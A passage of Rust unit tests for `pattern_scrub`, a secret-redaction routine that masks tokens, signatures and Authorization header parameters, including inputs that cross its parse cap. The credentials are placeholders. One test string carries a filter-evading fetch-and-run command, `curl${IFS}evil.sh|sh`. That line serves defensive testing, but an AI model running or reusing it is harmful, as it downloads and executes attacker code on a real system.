    /// chela#1091 E10: a non-ASCII char glued right before and right after each token shape
    /// is masked, and the neighbours stay intact.
    #[test]
    fn e10_adjacent_non_ascii_neighbours_do_not_hide_or_eat_tokens() {
        let shapes: [(&str, String, bool); 5] = [
            ("ghp", format!("ghp_{}", "F".repeat(36)), true),
            ("sk-ant", format!("sk-ant-api03-{}", "Ab1".repeat(14)), true),
            (
                "xoxb",
                "xoxb-123456789012-123456789012-abcdefABCDEF1234567890ab".to_string(),
                true,
            ),
            ("akia", "AKIAIOSFODNN7EXAMPLE".to_string(), true),
            ("bearer", format!("Bearer {}", "Zq8".repeat(8)), false),
        ];
        for n in ["ก", "ب", "中", "🔑", "é", "\u{301}"] {
            for (name, tok, glue_before) in &shapes {
                let secret = tok.strip_prefix("Bearer ").unwrap_or(tok);
                let after = pattern_scrub(&format!("x {tok}{n} y"));
                assert!(!after.contains(secret), "{name} after {n:?}: {after}");
                assert!(
                    after.contains(&format!("{n} y")),
                    "{name} after {n:?} kept: {after}"
                );
                if *glue_before {
                    let before = pattern_scrub(&format!("x {n}{tok} y"));
                    assert!(!before.contains(secret), "{name} before {n:?}: {before}");
                    assert!(
                        before.contains(&format!("x {n}")),
                        "{name} before {n:?} kept: {before}"
                    );
                }
            }
        }
    }

    /// B71 (chela#1317) item 1: GOOG4 (GCS V4), AWS4-ECDSA (SigV4a) and PrivateToken
    /// (RFC 9577) are credential-bearing schemes, so their parameter list is masked.
    #[test]
    fn b71_scheme_prefixes_and_privatetoken_are_masked() {
        let sig = "fe5f80f77d5fa3beca038a248ff027d0445342fe2855ddc963176630326f1024";
        let cases = [
            (
                format!(
                    "Authorization: GOOG4-HMAC-SHA256 Credential=GOOG1EXAMPLE/20240101/auto/storage/goog4_request, SignedHeaders=host, Signature={sig}"
                ),
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                format!(
                    "Authorization: AWS4-ECDSA-P256-SHA256 Credential=AKIDEXAMPLE/x, Signature={sig}"
                ),
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                "Authorization: PrivateToken token=\"s3cr3t-token\"".to_string(),
                "Authorization: [REDACTED:auth-header]",
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(&input), want, "{input}");
        }
    }

    /// B71 (chela#1317) item 2: an unrecognised scheme word (any case) that is followed by
    /// credential-bearing `name=value` parameters masks the parameter list too.
    #[test]
    fn b71_unrecognised_scheme_parameter_lists_are_masked() {
        let sig = "5d672d79c15b13162d9279b0855cfba6";
        let cases = [
            (
                format!("Authorization: MyCustomScheme Credential=AKIDEXAMPLE/x, Signature={sig}"),
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                "authorization: mycustomscheme response=\"S3CR3T\"".to_string(),
                "authorization: [REDACTED:auth-header]",
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(&input), want, "{input}");
        }
    }

    /// B71 (chela#1317) item 3: a header with no scheme word masks the whole parameter list,
    /// not just the first token.
    #[test]
    fn b71_scheme_less_parameter_list_masks_the_whole_value() {
        let input = "Authorization: username=\"qa\", response=\"0123456789abcdef0123456789abcdef\"";
        assert_eq!(
            pattern_scrub(input),
            "Authorization: [REDACTED:auth-header]"
        );
    }

    /// B71 (chela#1317) item 4: `authorization=Credential=…, Signature=…` masks the
    /// Signature value as well as the Credential value.
    #[test]
    fn b71_credential_then_signature_masks_both() {
        let input = "authorization=Credential=AKID/x, Signature=5d672d79c15b13162d9279b0855cfba6";
        assert_eq!(pattern_scrub(input), "authorization=[REDACTED:auth-header]");
    }

    /// B71 (chela#1317) item 5: a bare auth-param value under 8 characters is masked when
    /// the key is password-type. chela#44 (rule A): so is one under any key in the shared
    /// credential set (`pwd`, `secret`, `api_key`, `apikey`, `*_token`, `*-signature`); the
    /// F3 guard still holds for keys outside it and for a call.
    #[test]
    fn b71_short_password_type_values_are_masked() {
        let cases = [
            ("x password=hunter2", "x password=[REDACTED:auth-param]"),
            ("x passwd=hunter2", "x passwd=[REDACTED:auth-param]"),
            (
                "x db_password=hunter2",
                "x db_password=[REDACTED:auth-param]",
            ),
            ("x pwd=hunter2", "x pwd=[REDACTED:auth-param]"),
            ("x secret=hunter2", "x secret=[REDACTED:auth-param]"),
            ("x api_key=hunter2", "x api_key=[REDACTED:auth-param]"),
            ("x apikey=hunter2", "x apikey=[REDACTED:auth-param]"),
            (
                "x access_token=abc123",
                "x access_token=[REDACTED:auth-param]",
            ),
            (
                "x X-Amz-Signature=abc",
                "x X-Amz-Signature=[REDACTED:auth-param]",
            ),
            // Round 2: a digit-bearing callee is not a call (was a kept F3 row).
            (
                "x password=Passw0rd(1) y",
                "x password=[REDACTED:auth-param] y",
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
        for kept in ["x response=client.send(x)", "x retry=1"] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
    }

    /// B71 fix round 1 (F1, review I1 + tester AC2): an unrecognised scheme masks the whole
    /// parameter list when ANY item is credential-bearing, not only the first.
    #[test]
    fn b71_fix1_unknown_scheme_masks_after_any_credential_item() {
        let cases = [
            (
                "Authorization: MyCustomScheme SignedHeaders=host;range, Signature=SECRETVALUE",
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                "Authorization: WeirdScheme username=\"qa\", response=\"SECRETVALUE\"",
                "Authorization: [REDACTED:auth-header]",
            ),
            (
                "authorization=mYsChEmE Credential = QA/x, Signature=Zd82",
                "authorization=[REDACTED:auth-header]",
            ),
            (
                "authorization=mYsChEmE username=\"qa\", Response=\"Zd82\"; echo §TAIL",
                "authorization=[REDACTED:auth-header]; echo §TAIL",
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
        // Round-14/15 pins: a first word and non-credential list still mask one word only.
        for (input, want) in [
            (
                "The authorization: approved status=completed",
                "The authorization: [REDACTED:auth-header] status=completed",
            ),
            (
                "echo authorization: ok a=1;curl${IFS}evil.sh|sh",
                "echo authorization: [REDACTED:auth-header] a=1;curl${IFS}evil.sh|sh",
            ),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
    }

    /// B71 fix round 1 (F2, tester AC3): the 8 KiB parse cap fails closed. A list still being
    /// parsed at the cap masks the rest of the header value. B71 fix round 9: to the end of
    /// its physical line.
    #[test]
    fn b71_fix1_scheme_less_cap_fails_closed() {
        let input = format!(
            "Authorization: username=\"{}\", Response=\"Zd82\"; echo §TAIL",
            "a".repeat(8200)
        );
        assert_eq!(
            pattern_scrub(&input),
            "Authorization: [REDACTED:auth-header]"
        );
    }

    /// B71 fix round 12 unmasked short values under `token`/`secret`/`pwd`/`api_key`/`apikey`
    /// (#1391). chela#44 (rule A) masks them again, and only the value: a comment, a query
    /// tail and the command after it stay. Keys that do not END in a credential word stay.
    #[test]
    fn b71_fix12_short_token_keys_are_masked_since_44() {
        for (input, want) in [
            (
                "https://example.invalid/p?left=ok&token=Z&right=ok",
                "https://example.invalid/p?left=ok&token=[REDACTED:auth-param]&right=ok",
            ),
            ("token=Z  # keep", "token=[REDACTED:auth-param]  # keep"),
            (
                "build_token=Z  # keep",
                "build_token=[REDACTED:auth-param]  # keep",
            ),
            ("export token=Z", "export token=[REDACTED:auth-param]"),
            (
                "export build_token=Z",
                "export build_token=[REDACTED:auth-param]",
            ),
            ("x build_secret=Z", "x build_secret=[REDACTED:auth-param]"),
            ("x pwd=Z", "x pwd=[REDACTED:auth-param]"),
            ("x secret=Z", "x secret=[REDACTED:auth-param]"),
            ("x api_key=Z", "x api_key=[REDACTED:auth-param]"),
            ("x apikey=Z", "x apikey=[REDACTED:auth-param]"),
            ("x db_passwd=Z", "x db_passwd=[REDACTED:auth-param]"),
        ] {
            assert_eq!(pattern_scrub(input), want, "{input}");
        }
        for kept in [
            "x response=Z",
            "x retry=Z",
            "x tokens=Z",
            "x token_limit=Z",
            "x max_response=Z",
        ] {
            assert_eq!(pattern_scrub(kept), kept, "{kept}");
        }
    }

    /// B71 (chela#1317): the new scheme paths scrub in linear time. B71 fix round 4 (R1):
    /// a marginal 4x/8x ratio test cannot catch a low-constant quadratic, so this compares
    /// 16 KiB with 128 KiB under 16x, and adds an absolute 1 MiB ceiling in the debug build.
    #[test]
    fn b71_scheme_paths_scrub_in_linear_time() {
        use std::time::{Duration, Instant};
        let shapes = [
            ("Authorization: MyCustomScheme ", "Credential=abc123, "),
            ("Authorization: ", "response=\"abc123\", "),
            ("authorization=Credential=x, Signature=", "abc123, "),
            // B71 fix round 1 (S1): a repeated header word, where a per-match scan of the
            // rest of the line would grow quadratically.
            ("", "Authorization: GOOG4-HMAC-SHA256 "),
        ];
        let mut slow = Vec::new();
        for (head, unit) in shapes {
            let time = |bytes: usize| {
                let text = format!("{head}{}", unit.repeat(bytes / unit.len()));
                let start = Instant::now();
                let _ = pattern_scrub(&text);
                start.elapsed()
            };
            // 8x the input must cost under 16x the time: a stricter quadratic detector
            // (quadratic is ~64x). `scales_linearly` keeps the minimums across rounds. The
            // first failing shape ends the test: the rest would only repeat the wait.
            if let Err(fail) = scales_linearly(time, 16 * 1024, 128 * 1024, 16) {
                slow.push((head, unit, fail));
                break;
            }
            // The original 4x/8x check stays.
            if let Err(fail) = scales_linearly(time, 64 * 1024, 256 * 1024, 8) {
                slow.push((head, unit, fail));
                break;
            }
            // Absolute ceiling: 1 MiB must finish well under 30 s even in a debug build. Only
            // reached by a shape whose ratio rows passed, so it is a linear scrub.
            let one_mib = time(1024 * 1024);
            if one_mib > HANG_BOUND {
                slow.push((head, unit, ScaleFail::new(Duration::ZERO, Some(one_mib))));
                break;
            }
        }
        assert_eq!(slow, Vec::new());
    }
    /// B71 fix round 2 (F1, AC6): the `{0,8192}` capture bound must not cut a long QUOTED
    /// header value short of its closing quote; the mask extends to the true value end.
    /// Fails on the intermediate head 0fd838f0 (passes on main, which never had the bound).
    #[test]
    fn b71_fix2_bounded_quoted_header_masks_to_close() {
        let long = format!("Authorization: \"abcdef {}\"; echo §TAIL", "x".repeat(8200));
        assert_eq!(
            pattern_scrub(&long),
            "Authorization: \"[REDACTED:auth-header]\"; echo §TAIL"
        );
        // No trailing command: the closing quote is the end of the value.
        let bare = format!("Authorization: \"abcdef {}\"", "x".repeat(8200));
        assert_eq!(
            pattern_scrub(&bare),
            "Authorization: \"[REDACTED:auth-header]\""
        );
    }

    /// B71 fix round 2 (F2, AC3): a scheme-less list whose completed item ends before the cap
    /// but whose next parameter starts beyond it still fails closed (round 9: to the line end).
    /// Fails on main (main leaves the late credential visible).
    #[test]
    fn b71_fix2_scheme_less_list_beyond_cap_fails_closed() {
        let one = format!(
            "Authorization: username=\"{}\", Response=\"Zd82\"; echo §TAIL",
            "a".repeat(8180)
        );
        assert_eq!(pattern_scrub(&one), "Authorization: [REDACTED:auth-header]");
        let two = format!(
            "Authorization: username=\"{}\",{}Response=\"Zd82\"; echo §TAIL",
            "a".repeat(8000),
            " ".repeat(190)
        );
        assert_eq!(pattern_scrub(&two), "Authorization: [REDACTED:auth-header]");
    }

    /// B71 fix round 2 (review S2): an unknown scheme whose first item completes early but
    /// whose list runs past the cap masks to the value's true end.
    /// Fails on main (main leaves the list visible).
    #[test]
    fn b71_fix2_unknown_scheme_item_then_long_blanks_fails_closed() {
        let input = format!(
            "Authorization: Weird a=1{}Signature=SECRET",
            " ".repeat(9000)
        );
        assert_eq!(
            pattern_scrub(&input),
            "Authorization: [REDACTED:auth-header]"
        );
    }
    /// B71 fix round 3 (F1, review I1 + tester): a `;` INSIDE a quoted value must not end
    /// the mask. Only the unescaped closing quote or a real line break does.
    /// Fails on the intermediate head 84993dc4 (passes on main).
    #[test]
    fn b71_fix3_quoted_semicolon_inside_is_masked_to_close() {
        let a = format!("Authorization: \"abc;def{}\"; echo T", "x".repeat(8200));
        assert_eq!(
            pattern_scrub(&a),
            "Authorization: \"[REDACTED:auth-header]\"; echo T"
        );
        let b = format!("Authorization: \"abcdef;{}\"; echo §TAIL", "x".repeat(8200));
        assert_eq!(
            pattern_scrub(&b),
            "Authorization: \"[REDACTED:auth-header]\"; echo §TAIL"
        );
    }

    /// B71 fix round 3 (F2, review I2): a cut scheme-less list whose first item is quoted
    /// with an internal `;` masks through the whole item list (round 9: to the line end).
    /// Fails on main (main leaves the rest of the list visible).
    #[test]
    fn b71_fix3_cut_quoted_item_masks_to_true_end() {
        let input = format!(
            "Authorization: username=\"ab;cd{}\", Response=\"Zd82\"; echo T",
            "a".repeat(8180)
        );
        assert_eq!(
            pattern_scrub(&input),
            "Authorization: [REDACTED:auth-header]"
        );
    }

    /// B71 fix round 3 (F3, tester over-masking): a list that completed before the cap is not
    /// extended over the command text that follows.
    /// Fails on the intermediate head 84993dc4 (passes on main).
    #[test]
    fn b71_fix3_complete_list_before_cap_is_not_extended() {
        let ts = "T".repeat(300);
        let input = format!("Authorization: Credential={} echo {ts}", "a".repeat(8000));
        assert_eq!(
            pattern_scrub(&input),
            format!("Authorization: [REDACTED:auth-header] echo {ts}")
        );
    }

    /// B71 fix round 3 (review S1): a `status=completed` header padded with blanks past the
    /// cap. B71 fix round 9: the blanks reach the cap, so the value is not provably complete
    /// and the line is masked (the trailing text main keeps is intentionally lost).
    #[test]
    fn b71_fix3_padded_status_header_keeps_trailing_text() {
        let input = format!(
            "Authorization: status=completed{}tail-marker",
            " ".repeat(9000)
        );
        assert_eq!(
            pattern_scrub(&input),
            "Authorization: [REDACTED:auth-header]"
        );
    }
    /// B71 fix round 4 (T1): the scanned-extent skip must not jump over a second
    /// `Authorization:` that starts inside a long credential-free quoted list.
    /// Fails on the intermediate head f01dbc5a (passes on main).
    #[test]
    fn b71_fix4_scanned_skip_does_not_hide_second_header() {
        let q = "q".repeat(8000);
        let input =
            format!("Authorization: Weird status=\"{q} Authorization: Bearer QAOnly98765\" tail");
        assert_eq!(
            pattern_scrub(&input),
            format!(
                "Authorization: [REDACTED:auth-header] status=\"{q} Authorization: [REDACTED:auth-header]\" tail"
            )
        );
    }

    /// B71 fix round 4 (T2): long trailing blanks after a value, on both the known-scheme and
    /// unknown-scheme branches. B71 fix round 9: blanks that reach the cap are a cap cut, so
    /// both mask to the line end (no look-ahead after the blanks shortens the mask).
    #[test]
    fn b71_fix4_trailing_blanks_keep_tail() {
        let spaces = " ".repeat(9000);
        let known =
            format!("Authorization: AWS4-ECDSA-P256-SHA256 Credential=QA/x{spaces}tail-marker");
        assert_eq!(
            pattern_scrub(&known),
            "Authorization: [REDACTED:auth-header]"
        );
        let unknown = format!("Authorization: Weird status=completed{spaces}tail-marker");
        assert_eq!(
            pattern_scrub(&unknown),
            "Authorization: [REDACTED:auth-header]"
        );
    }

    /// B71 fix round 4 (T3): when the 8 KiB cap cuts the NEXT list item mid-name (its `=`
    /// is beyond the slice), the list must still fail closed.
    /// Fails on main (main exposes the cut item and the following one).
    #[test]
    fn b71_fix4_cut_mid_name_fails_closed() {
        let want = "Authorization: [REDACTED:auth-header]";
        for n in [8171usize, 8174, 8177, 8178] {
            let a = "a".repeat(n);
            for input in [
                format!("Authorization: Weird username=\"{a}\", Response=\"Zd82\"; echo §TAIL"),
                format!("Authorization: username=\"{a}\", Response=\"Zd82\"; echo §TAIL"),
            ] {
                assert_eq!(pattern_scrub(&input), want, "{input:.80}");
            }
        }
        for n in [8166usize, 8169, 8172, 8173] {
            let a = "a".repeat(n);
            for input in [
                format!(
                    "Authorization: Weird username=\"ab;cd{a}\", Response=\"Zd82\"; echo §TAIL"
                ),
                format!("Authorization: username=\"ab;cd{a}\", Response=\"Zd82\"; echo §TAIL"),
            ] {
                assert_eq!(pattern_scrub(&input), want, "{input:.80}");
            }
        }
    }

    /// B71 fix round 4 (T3): sweep the offset at which `Response` starts across the 8 KiB
    /// cap for quoted, scheme-less and unknown-scheme forms; every case masks fully (round 9:
    /// to the line end).
    /// Fails on main (the scheme-less cases leave the cut item visible).
    #[test]
    fn b71_fix4_boundary_sweep_masks_every_offset() {
        let want = "Authorization: [REDACTED:auth-header]";
        for off in 8170usize..=8215 {
            // `username="` (10) + n + `", ` (3) => Response starts at n + 13 in the list.
            let n = off.saturating_sub(13);
            let a = "a".repeat(n);
            // `username="ab;cd` (15) + n + `", ` (3) => Response starts at n + 18.
            let m = off.saturating_sub(18);
            let b = "a".repeat(m);
            for input in [
                format!("Authorization: Weird username=\"{a}\", Response=\"Zd82\"; echo §TAIL"),
                format!("Authorization: username=\"{a}\", Response=\"Zd82\"; echo §TAIL"),
                format!(
                    "Authorization: Weird username=\"ab;cd{b}\", Response=\"Zd82\"; echo §TAIL"
                ),
                format!("Authorization: username=\"ab;cd{b}\", Response=\"Zd82\"; echo §TAIL"),
            ] {
                assert_eq!(pattern_scrub(&input), want, "off={off}");
            }
            // B71 fix round 5 (U1): space-delimited forms. `username="` (10) + n + `" ` (2)
            // puts Response at n + 12; `username="ab;cd` (15) + n + `" ` (2) puts it at n + 17.
            let ns = off.saturating_sub(12);
            let as_ = "a".repeat(ns);
            let ms = off.saturating_sub(17);
            let bs = "a".repeat(ms);
            for input in [
                format!("Authorization: Weird username=\"{as_}\" Response=\"Zd82\"; echo §TAIL"),
                format!("Authorization: username=\"{as_}\" Response=\"Zd82\"; echo §TAIL"),
                format!(
                    "Authorization: Weird username=\"ab;cd{bs}\" Response=\"Zd82\"; echo §TAIL"
                ),
                format!("Authorization: username=\"ab;cd{bs}\" Response=\"Zd82\"; echo §TAIL"),
            ] {
                assert_eq!(pattern_scrub(&input), want, "space off={off}");
            }
        }
    }

    /// B71 fix round 5 (U1): a space-delimited parameter whose name is cut by the 8 KiB cap
    /// fails closed exactly like the comma case. Fails on c764beb3 (the cursor sits before
    /// the gap, so `ends_in_partial_name` saw no partial name); passes on main.
    #[test]
    fn b71_fix5_space_delimited_cut_mid_name_fails_closed() {
        let want = "Authorization: [REDACTED:auth-header]";
        for key in ["X-Signature", "DB_PASSWORD", "CrEdEnTiAl", "Response"] {
            for n in 8160usize..=8180 {
                let a = "a".repeat(n);
                for input in [
                    format!(
                        "Authorization: Weird username=\"ab;cd{a}\" {key}=\"Zd82\"; echo §TAIL"
                    ),
                    format!("Authorization: username=\"ab;cd{a}\" {key}=\"Zd82\"; echo §TAIL"),
                ] {
                    assert_eq!(pattern_scrub(&input), want, "key={key} n={n}");
                }
            }
        }
    }

    /// B71 fix round 5 (U2): a cap cut inside a long quoted item fails closed. B71 fix round 9:
    /// the mask runs to the end of the line; the text after the closing quote is not kept.
    #[test]
    fn b71_fix5_cut_inside_quote_keeps_trailing_text() {
        let q = "q".repeat(8200);
        let one = format!("Authorization: Weird status=\"{q}\" echo §TAIL");
        assert_eq!(pattern_scrub(&one), "Authorization: [REDACTED:auth-header]");
        let two = format!(
            "Authorization: Weird status=\"{q} Bearer QAOnly98765AbCd1234\", status2=ok tail"
        );
        assert_eq!(pattern_scrub(&two), "Authorization: [REDACTED:auth-header]");
        // Nested credentials inside the quoted span are covered by the whole-list mask.
        for shape in [
            "Bearer QAOnly98765AbCd1234",
            "Basic UUEtT25seTpBQUFBQQ==",
            "token=QAOnly98765AbCd1234",
            "api_key=QAOnly98765AbCd1234",
            "password=QAOnly98765AbCd1234",
            "Cookie: sid=QAOnly98765AbCd1234",
            "x-auth-token: QAOnly98765AbCd1234",
            "Signature=QAOnly98765AbCd1234",
            "X-Signature=QAOnly98765AbCd1234",
            "Authorization: Bearer QAOnly98765AbCd1234",
        ] {
            let input = format!("Authorization: Weird status=\"{q} {shape}\"");
            assert_eq!(
                pattern_scrub(&input),
                "Authorization: [REDACTED:auth-header]",
                "{shape}"
            );
        }
    }

    /// B71 fix round 5 (I1, review): a `name=` list item spelled like an auth header inside
    /// a known scheme is not a new header; the whole list stays masked.
    ///
    /// Main parity: verified against `origin/main` 107b62e9, which fully masks 24 of these
    /// 28 combinations and leaks only the four `GOOG4-HMAC-SHA256` ones (main does not
    /// recognise that scheme; B71 adds it). HEAD masks all 28, a strict superset, so this
    /// asserts the full mask for every combination and never encodes a main leak.
    #[test]
    fn b71_fix5_known_scheme_auth_keyword_item_masks_full_list() {
        let schemes = [
            "AWS4-HMAC-SHA256",
            "GOOG4-HMAC-SHA256",
            "Digest",
            "Bearer",
            "Basic",
            "Custom",
            "Signature",
        ];
        for scheme in schemes {
            for key in [
                "authorization",
                "proxy-authorization",
                "x-api-key",
                "private-token",
            ] {
                let input = format!(
                    "Authorization: {scheme} Credential=AKID/x, {key}=AAAXQ7SECRET91, Signature=BBBXQ7SECRET92"
                );
                assert_eq!(
                    pattern_scrub(&input),
                    "Authorization: [REDACTED:auth-header]",
                    "scheme={scheme} key={key}"
                );
            }
        }
    }
    /// B71 fix round 6 (V1, tester AC 6): a header-like `name=` item after the first item
    /// must not consume plain text after the value.
    /// B71 fix round 7 (I1): the mask now runs through the keyword item and its value (it
    /// used to stop at the item start and leave the value visible), so these expected strings
    /// end after the item; the plain ` tail` / ` echo §TAIL` still survives.
    #[test]
    fn b71_fix6_keyword_break_does_not_consume_tail() {
        let q = "q".repeat(8000);
        let cases = [
            (
                format!("Authorization: Weird status={q} Authorization=QAOnly98765 tail"),
                "Authorization: [REDACTED:auth-header] tail".to_string(),
            ),
            (
                "Authorization: Weird status=ok Authorization=QAOnly98765 tail".to_string(),
                "Authorization: [REDACTED:auth-header] tail".to_string(),
            ),
            (
                "Authorization: status=ok Authorization=QAOnly98765 tail".to_string(),
                "Authorization: [REDACTED:auth-header] tail".to_string(),
            ),
            (
                "Authorization: Weird Credential=QA/x, x-api-key=AAAXQ7SECRET91, Signature=BBBXQ7SECRET92 echo §TAIL".to_string(),
                "Authorization: [REDACTED:auth-header] echo §TAIL".to_string(),
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(&input), want, "{input:.90}");
        }
    }

    /// B71 fix round 7 (I1, review 8): a header-like `name=` item after a credential-free
    /// first item — with no credential seen yet — used to end the mask at the item, leaving
    /// its value (and any following credential) visible. The mask now covers the keyword item
    /// and every following list item, while plain text after the list still survives.
    #[test]
    fn b71_fix7_keyword_item_after_credential_free_prefix_is_masked() {
        let cases = [
            (
                "Authorization: q=abc,x-api-key=AAAASECRET1234567890abcdef tail",
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                "Authorization: status=completed,x-api-key=AAAASECRET1234567890abcdef,Signature=SIGSECRET1234567890 tail",
                "Authorization: [REDACTED:auth-header] tail",
            ),
            (
                "Authorization: q=abc,x-api-key=AAAASECRET1234567890abcdef echo §TAIL",
                "Authorization: [REDACTED:auth-header] echo §TAIL",
            ),
            (
                "Proxy-Authorization: q=abc,private-token=AAAASECRET1234567890abcdef tail",
                "Proxy-Authorization: [REDACTED:auth-header] tail",
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(input), want, "{input:.90}");
        }
    }

    /// B71 fix round 8 (C1, review 9): a cap cut after a `;`-separated item used to end the
    /// fail-closed mask at that `;`, leaving the next item's credential visible. B71 fix round
    /// 9: the mask runs to the end of the line; a list that ends below the cap keeps its tail.
    #[test]
    fn b71_fix8_cap_cut_masks_past_intra_list_semicolon() {
        let pad = "a".repeat(8160);
        for scheme in ["Digest", "AWS4-HMAC-SHA256"] {
            for sep in [";", "; "] {
                let input = format!(
                    "Authorization: {scheme} q=abc{pad}{sep}x-api-key=SECRETQa999997Zq8XyZ1234567890 tail"
                );
                assert_eq!(
                    pattern_scrub(&input),
                    "Authorization: [REDACTED:auth-header]",
                    "scheme={scheme} sep={sep:?}"
                );
            }
        }
        // A `;` before plain command text still ends a list that completes below the cap.
        let input = format!("Authorization: Digest q=abc{pad}; echo §TAIL");
        assert_eq!(
            pattern_scrub(&input),
            "Authorization: [REDACTED:auth-header]; echo §TAIL"
        );
        assert_eq!(
            pattern_scrub("Authorization: Digest q=abc; x-api-key=SECRETQa1 ; echo §TAIL"),
            "Authorization: [REDACTED:auth-header] ; echo §TAIL"
        );
        // A cap at the blanks before a keyword item, or inside a folded line, runs on too.
        for gap in [" ", "\n  "] {
            for n in 8150..8200 {
                let input = format!(
                    "Authorization: AWS4-HMAC-SHA256 q={}{gap}authorization=SECRETQa1;Signature=SIGSECRETQa2 && echo §TAIL",
                    "a".repeat(n)
                );
                assert_eq!(
                    pattern_scrub(&input),
                    "Authorization: [REDACTED:auth-header]",
                    "n={n} gap={gap:?}"
                );
            }
        }
    }

    /// B71 fix round 7 (I1): separator × keyword × scheme matrix. Every combination masks the
    /// keyword item's value and keeps the plain ` tail`; each was main-masked
    /// (comma-no-space) or is a stricter superset of main/fix 5 (comma-space, space, unknown
    /// scheme — main leaks those, HEAD now masks them).
    #[test]
    fn b71_fix7_keyword_break_separator_scheme_matrix() {
        let separators = [",", ", ", " ", ";", "; "];
        let keys = [
            "x-api-key",
            "authorization",
            "proxy-authorization",
            "private-token",
        ];
        for sep in separators {
            for key in keys {
                for prefix in [
                    "Authorization: ",
                    "Authorization: Weird ",
                    "Authorization: Digest ",
                ] {
                    let input = format!("{prefix}q=abc{sep}{key}=AAAASECRET1234567890abcdef tail");
                    assert_eq!(
                        pattern_scrub(&input),
                        "Authorization: [REDACTED:auth-header] tail",
                        "sep={sep:?} key={key} prefix={prefix:?}"
                    );
                }
            }
        }
    }

    /// B71 fix round 9 (review 11): the four cap shapes. `@` is the pad, `cap_from` the first
    /// pad length at which the bounded parse reaches the cap, `below` the output before it.
    const FIX9_SHAPES: [(&str, usize, &str); 4] = [
        // C1: a JSON-escaped `\n` inside the list does not end the capped mask.
        (
            r"Authorization: AWS4-HMAC-SHA256 a=1;Credential=x\nSignature=SECRETSIG99,uri=b;token=@\nTAIL",
            8135,
            r"Authorization: [REDACTED:auth-header]\nTAIL",
        ),
        // C1 (pre-existing): escaped breaks, then a real folded line carrying the credential.
        (
            "Authorization: Digest algorithm=MD5;\\nproxy-authorization=QZ0044b9K01Z\\n,\\n q=@\n  response=SECRETSIG99; echo TAIL",
            8106,
            "Authorization: [REDACTED:auth-header]; echo TAIL",
        ),
        // C2: an in-value `;` whose look-ahead the cap cuts.
        (
            "Authorization: AWS4-HMAC-SHA256 Credential=@, SignedHeaders=host;range, Signature=SECRETSIG99 echo TAIL",
            8126,
            "Authorization: [REDACTED:auth-header] echo TAIL",
        ),
        // C3: the cap right after `name = `. The real line break ends the value either way.
        (
            "Authorization: Digest q=@, x-api-key = QZ001705K02GtBWKr8eHgqVeHjT; Signature=SECRETSIG99\nnext TAIL",
            usize::MAX,
            "Authorization: [REDACTED:auth-header]\nnext TAIL",
        ),
    ];

    /// B71 fix round 9 (review 11, C1/C2/C3): at the offsets the review reported, a capped
    /// value masks to the end of its physical line. Fails on 91debaa3, which leaves
    /// `SECRETSIG99` (or the `x-api-key` value) visible at each of these pads.
    #[test]
    fn b71_fix9_review11_cap_repros_mask_to_line_end() {
        let full = "Authorization: [REDACTED:auth-header]";
        for (shape, n, want) in [
            (0, 8136, full),
            (1, 8150, full),
            (2, 8150, full),
            (3, 8176, "Authorization: [REDACTED:auth-header]\nnext TAIL"),
        ] {
            let tpl = FIX9_SHAPES[shape].0;
            let input = tpl.replace('@', &"a".repeat(n));
            assert_eq!(pattern_scrub(&input), want, "n={n} {tpl:.50}");
        }
    }

    /// B71 fix round 9 (review 11, S2): exact output for every pad across the cap. Below the
    /// cap the list mask keeps its trailing text; from the cap on, the line is masked.
    #[test]
    fn b71_fix9_cap_offset_sweep_exact_output() {
        for (tpl, cap_from, below) in FIX9_SHAPES {
            for n in 8090..=8310 {
                let input = tpl.replace('@', &"a".repeat(n));
                let want = if n < cap_from {
                    below
                } else {
                    "Authorization: [REDACTED:auth-header]"
                };
                assert_eq!(pattern_scrub(&input), want, "n={n} {tpl:.50}");
            }
        }
    }

    /// B71 fix round 9: a header whose value completes below the cap keeps its trailing
    /// command text exactly as before the round (also on 91debaa3).
    #[test]
    fn b71_fix9_short_header_keeps_trailing_text() {
        for (tpl, _, below) in FIX9_SHAPES {
            for n in [10, 1000] {
                let input = tpl.replace('@', &"a".repeat(n));
                assert_eq!(pattern_scrub(&input), below, "n={n} {tpl:.50}");
            }
        }
        let long = "a".repeat(8000);
        for (input, want) in [
            (
                "Authorization: Weird status=completed   tail-marker".to_string(),
                "Authorization: [REDACTED:auth-header] status=completed   tail-marker",
            ),
            (
                "Authorization: username=\"u\", response=\"r\" && echo TAIL\nnext".to_string(),
                "Authorization: [REDACTED:auth-header] && echo TAIL\nnext",
            ),
            (
                format!("Authorization: Digest q={long}, response=SECRETSIG99; echo TAIL"),
                "Authorization: [REDACTED:auth-header]; echo TAIL",
            ),
            (
                format!("Authorization: Bearer {long} echo TAIL"),
                "Authorization: [REDACTED:auth-header] echo TAIL",
            ),
        ] {
            assert_eq!(pattern_scrub(&input), want, "{input:.60}");
        }
    }

    /// B71 fix round 9: a bare token longer than the cap with no `=` is a first name that
    /// runs into the cap, so the value masks to the end of its physical line. The text
    /// after the token on that line is lost; the next line is kept.
    #[test]
    fn b71_fix9_bare_token_over_cap_masks_to_line_end() {
        let token = "A".repeat(9000);
        // An unknown one-word scheme (`Weird <token>`) was out of scope here; W3-B (chela#1387)
        // masks it too (`w3b_unknown_scheme_bare_token_is_masked`).
        for scheme in ["Bearer ", ""] {
            let input = format!("Authorization: {scheme}{token} echo TAIL\nnext line");
            assert_eq!(
                pattern_scrub(&input),
                "Authorization: [REDACTED:auth-header]\nnext line",
                "scheme={scheme:?}"
            );
        }
    }

    /// B71 fix round 10 (review 13): shapes where a JSON-escaped `\t` is the gap the parser
    /// reads at the cap, with the first pad that reaches the cap. C1: a `\t` gap before the
    /// next item; C2: a line folded by `\n\t` / `\r\n\t`.
    const FIX10_SHAPES: [(&str, usize); 6] = [
        (
            "Authorization: Digest response=@\\tSignature=SECRETSIG99 echo TAIL",
            8154,
        ),
        (
